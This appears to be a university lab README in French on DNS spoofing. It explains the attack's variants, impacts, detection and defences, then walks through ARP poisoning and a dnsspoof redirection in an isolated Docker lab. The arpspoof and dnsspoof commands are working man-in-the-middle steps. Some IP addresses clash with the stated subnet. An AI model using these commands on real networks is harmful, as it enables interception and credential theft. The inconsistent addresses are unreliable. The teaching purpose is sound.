[# Project-DNS-Spoofing
Projet M1 Informatique Réseaux et Sécurité - TP DNS Spoofing
](https://www.proofpoint.com/fr/threat-reference/dns-spoofing)

## Qu'est ce que le DNS Spoofing ?

### 1. Définition

Le DNS spoofing (ou DNS cache poisoning) consiste à faire renvoyer à une victime une fausse réponse DNS. Le nom de domaine légitime (`banque.fr`) est alors associé à une adresse IP contrôlée par l’attaquant. La victime saisit la bonne adresse, mais son navigateur se connecte au mauvais serveur.

Cette attaque exploite une faiblesse de conception du DNS : à l’origine, aucune authentification des réponses n’était prévue. Le client accepte la réponse qui semble correcte et arrive en premier.

### 2. Rappel du fonctionnement du DNS

1. Le client demande l’IP d’un nom à son résolveur (box, DNS d’entreprise, 8.8.8.8, etc.).
2. Si la réponse n’est pas en cache, le résolveur interroge les serveurs racine, puis TLD, puis le serveur faisant autorité pour le domaine.
3. Le résolveur met la réponse en cache pendant la durée du TTL et la renvoie au client.

Cette communication utilise UDP, port 53, avec un identifiant de transaction de 16 bits pour associer une réponse à sa requête. Les échanges sont en clair et sans signature par défaut.

### 3. Couche visée

- **Couche application** (couche 7 OSI) : c’est le protocole DNS lui-même qui est détourné.
- **Transport** : UDP, sans connexion et sans mécanisme de validation de l’émetteur, ce qui facilite la falsification des réponses.
- **Réseau** : l’usurpation de l’adresse IP source du serveur DNS légitime est utilisée dans certaines variantes.

Le DNS spoofing est souvent combiné à une attaque de couche 2 (ARP spoofing) pour se placer en position d’homme du milieu sur un réseau local. Ce sont deux attaques distinctes.

### 4. Quelle donnée est ciblée ?

**Donnée falsifiée** : la correspondance nom → adresse (enregistrements A/AAAA principalement, mais aussi CNAME, MX pour les e-mails, NS pour la délégation).

**Donnée récupérée** : l’attaquant ne vole pas directement une donnée DNS. Il obtient du trafic redirigé vers son serveur, ce qui lui permet de collecter :

- identifiants et mots de passe saisis sur un faux site (phishing),
- cookies de session et codes MFA (via un proxy inverse),
- données bancaires ou personnelles,
- e-mails, si les enregistrements MX sont détournés.

Il peut aussi servir des fichiers malveillants à la place de mises à jour légitimes.

### 5. Principales variantes

| Variante | Principe |
| --- | --- |
| **Cache poisoning** | L’attaquant envoie au résolveur de fausses réponses en espérant deviner l’identifiant de transaction (16 bits) et le port source avant la vraie réponse. Si elle est acceptée, elle reste en cache jusqu’à expiration du TTL et touche tous les clients du résolveur. |
| **Attaque Kaminsky (2008)** | Variante efficace du cache poisoning : requêtes sur des sous-domaines aléatoires inexistants, ce qui permet de multiplier les tentatives sans attendre l’expiration du cache. Elle a conduit à la randomisation du port source. |
| **Spoofing local (MITM)** | Sur un même réseau (Wi-Fi public, LAN), l’attaquant intercepte la requête DNS (via ARP spoofing, faux point d’accès, faux serveur DHCP) et répond avant le serveur légitime. Touche seulement les clients du réseau. |
| **DNS hijacking** | Modification de la configuration au lieu d’une falsification de paquets : routeur compromis, malware modifiant les paramètres DNS ou le fichier `hosts`, compte du registrar piraté, serveur DNS compromis. |

### **6. Déroulement type (cache poisoning)**

1. Client → requête www.exemple.fr →Résolveur
2. Résolveur → (2) requête → Serveur faisant autorité
3. Attaquant → (3) fausses réponses (ID/port devinés) → Résolveur
4. Résolveur : accepte la première réponse valide en apparence → cache empoisonné
5. Client suivant → reçoit la fausse IP depuis le cache

### 7. Impacts

- Phishing difficile à repérer (URL correcte).
- Interception ou modification du trafic.
- Diffusion de malwares.
- Indisponibilité d’un service (redirection vers une IP invalide).
- Contournement de certaines protections si le trafic n’est pas chiffré.

### 8. Détection

- Un site légitime qui affiche une alerte de certificat (le faux serveur ne peut généralement pas présenter un certificat valide pour le domaine).
- Résolution différente selon les résolveurs interrogés (`dig @8.8.8.8` vs résolveur local).
- Réponses multiples pour un même identifiant de transaction dans les journaux ou une capture réseau.
- Surveillance des changements d’enregistrements et des TTL inhabituels.

### 9. Protections

**Côté serveurs DNS / infrastructure**

- **DNSSEC** : les enregistrements sont signés, et le résolveur valide la chaîne de confiance depuis la racine. Il garantit l’authenticité et l’intégrité des réponses, mais pas la confidentialité. Son déploiement reste partiel et les clients finaux ne valident pas toujours.
- **Randomisation de l’ID et du port source** (RFC 5452), qui augmente fortement l’espace à deviner.
- **Encodage 0x20** (casse aléatoire dans la requête) et **DNS cookies** (RFC 7873) comme défenses complémentaires.
- Contrôle de « bailiwick » : rejet des enregistrements hors du périmètre de la zone interrogée.
- Résolveurs à jour, récursion limitée aux clients autorisés.
- Sécurisation du compte registrar : MFA, registry lock.

**Côté réseau local**

- DHCP snooping et Dynamic ARP Inspection sur les commutateurs.
- 802.1X pour contrôler l’accès au réseau.
- Intégrité des routeurs : mot de passe d’administration changé, firmware à jour.

**Côté utilisateur / application**

- **DoT / DoH / DoQ** : chiffrement entre le client et le résolveur, ce qui empêche l’interception et la modification sur le trajet. Le résolveur lui-même doit rester de confiance.
- **HTTPS avec validation stricte des certificats**, HSTS et certificate pinning pour les applications sensibles : même avec une fausse IP, l’attaquant ne peut pas se faire passer pour le site.
- VPN sur les réseaux non fiables.
- Ne pas passer outre les alertes de certificat.

### 10. Points à retenir

- Le DNS spoofing falsifie la résolution de noms, pas le site lui-même.
- La cause racine est l’absence d’authentification des réponses DNS en UDP.
- Aucune défense unique ne suffit : DNSSEC (authenticité) + DoT/DoH (confidentialité sur le trajet) + HTTPS (protection de bout en bout) se complètent.)

## Le Tp : 
### Architecture du laboratoire

Le fichier `docker-compose.yml` déploie trois conteneurs isolés sur le sous-réseau virtuel `10.254.99.0/24` :

| Rôle | Conteneur | Adresse IP | Description |
| :--- | :--- | :--- | :--- |
| **Victime** | `victime` | `10.254.99.10` | Poste client configuré pour interroger `172.20.0.53` |
| **Serveur DNS** | `dns_legitime` | `10.254.99.53` | Résolveur DNS légitime du réseau local |
| **Attaquant** | `attaquant` | `10.254.99.66` | Machine Kali Linux équipée de `dsniff` (`arpspoof`, `dnsspoof`) |

---

### Prérequis :

* **Docker** et **Docker Compose** installés et fonctionnels.
* **Git** pour cloner ce dépôt.

---

### Déroulé du TP :

#### 1. Cloner le dépôt et démarrer le labo :

Ouvrez un terminal sur votre machine hôte et lancez l'environnement isolé :

```bash
git clone https://github.com/Sinfixx/Project-DNS-Spoofing.git
cd Project-DNS-Spoofing
docker compose up -d
```

Accédez ensuite au shell de la machine attaquant :

```bash
docker exec -it attaquant bash
```

#### 2. Préparer les outils et la fausse entrée DNS :

Créez le fichier d'association qui redirigera le domaine interne intranet.ecole.local vers l'IP de l'attaquant (172.20.0.66) :

```bash
echo "10.254.99.66 intranet.ecole.local" > /tmp/faux_dns.txt
```

Vérification : 
```bash 
cat /tmp/faux_dns.txt 
```
doit retourner 10.254.99.66 intranet.ecole.local

#### 3. Lancer l'attaque Man-in-the-Middle & DNS Spoofing. 

Empoisonner les caches ARP en arrière-plan pour placer attaquant entre victime (.10) et dns_legitime (.53) 
```bash
arpspoof -i eth0 -t 10.254.99.10 10.254.99.53 >/dev/null 2>&1 &
arpspoof -i eth0 -t 10.254.99.53 10.254.99.10 >/dev/null 2>&1 &
```
Démarrer l'usurpation DNS en écoutant les requêtes UDP sur le port 53 
```bash
dnsspoof -i eth0 -f /tmp/faux_dns.txt
```
Le terminal affiche dnsspoof: listening on eth0 [udp dst port 53 and not src 10.254.99.66]. Laissez ce terminal ouvert.

#### 4. Vérifier l'impact côté victime : 

Ouvrez un second terminal sur votre machine hôte et simulez une requête de résolution de nom depuis la machine victime :
```bash
docker exec -it victime nslookup -type=A intranet.ecole.local
```
Résultats attendus :

* Côté victime : La résolution renvoie :
Non-authoritative answer:
Name:   intranet.ecole.local
Address: 10.254.99.66

*  Côté attaquant : dnsspoof affiche une ligne de log indiquant qu'une fausse réponse DNS a été envoyée à 10.254.99.10. exemple: 

0.254.99.10.47852 > 10.254.99.53.53:  16588+ A? intranet.ecole.local


#### Nettoyage : 

Une fois le TP terminé, fermez les terminaux des conteneurs (exit) et supprimez l'infrastructure virtuelle depuis la machine hôte 

```bash
docker compose down
```